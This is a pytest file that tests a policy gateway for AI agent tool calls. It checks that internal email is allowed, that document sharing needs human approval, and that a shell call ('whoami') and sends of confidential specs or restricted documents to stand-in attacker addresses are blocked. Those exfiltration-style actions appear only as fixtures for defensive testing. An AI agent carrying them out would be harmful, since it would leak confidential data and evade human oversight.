import pytest
from app.models.schemas import ToolActionProposal, GatewayDecisionType, RiskCategory
from app.policies.engine import PolicyEngine

@pytest.fixture
def policy_engine():
    return PolicyEngine("v1.0.0")

def test_allowed_internal_action(policy_engine):
    action = ToolActionProposal(
        action_id="ACT-T01",
        run_id="RUN-T01",
        tool="email.send",
        parameters={
            "to": "sarah.chen@trustmesh.internal",
            "subject": "Roadmap Sync",
            "body": "Meeting at 2 PM confirmed."
        }
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.ALLOW
    assert risk < 40.0
    assert cat in [RiskCategory.LOW, RiskCategory.MEDIUM]

def test_blocked_external_recipient(policy_engine):
    action = ToolActionProposal(
        action_id="ACT-T02",
        run_id="RUN-T01",
        tool="email.send",
        parameters={
            "to": "exfil@shadow-syndicate.io",
            "subject": "Confidential Spec",
            "body": "Secret payload"
        }
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.BLOCK
    assert risk > 80.0
    assert cat == RiskCategory.CRITICAL
    assert "blacklisted" in explanation.lower() or "unauthorized egress" in explanation.lower()

def test_blocked_unknown_tool(policy_engine):
    action = ToolActionProposal(
        action_id="ACT-T03",
        run_id="RUN-T01",
        tool="system.shell",
        parameters={"cmd": "whoami"}
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.BLOCK
    assert cat == RiskCategory.CRITICAL

def test_fail_closed_on_schema_error(policy_engine):
    # Missing required parameter 'to'
    action = ToolActionProposal(
        action_id="ACT-T04",
        run_id="RUN-T01",
        tool="email.send",
        parameters={"subject": "Missing recipient"}
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.BLOCK
    assert "Invalid parameter" in explanation or "Missing recipient" in explanation

def test_sensitive_operation_requires_approval(policy_engine):
    action = ToolActionProposal(
        action_id="ACT-T05",
        run_id="RUN-T01",
        tool="documents.share",
        parameters={
            "doc_id": "DOC-003",
            "target_user": "marcus.vance@trustmesh.internal",
            "permission": "read"
        }
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.REQUIRE_APPROVAL
    assert "Human approval required" in explanation

def test_restricted_document_external_export_blocked(policy_engine):
    action = ToolActionProposal(
        action_id="ACT-T06",
        run_id="RUN-T01",
        tool="documents.share",
        parameters={
            "doc_id": "DOC-001",
            "target_user": "external@attacker.com",
            "permission": "read"
        }
    )
    decision, risk, cat, factors, explanation = policy_engine.evaluate(action)
    assert decision == GatewayDecisionType.BLOCK
    assert risk == 100.0
    assert cat == RiskCategory.CRITICAL
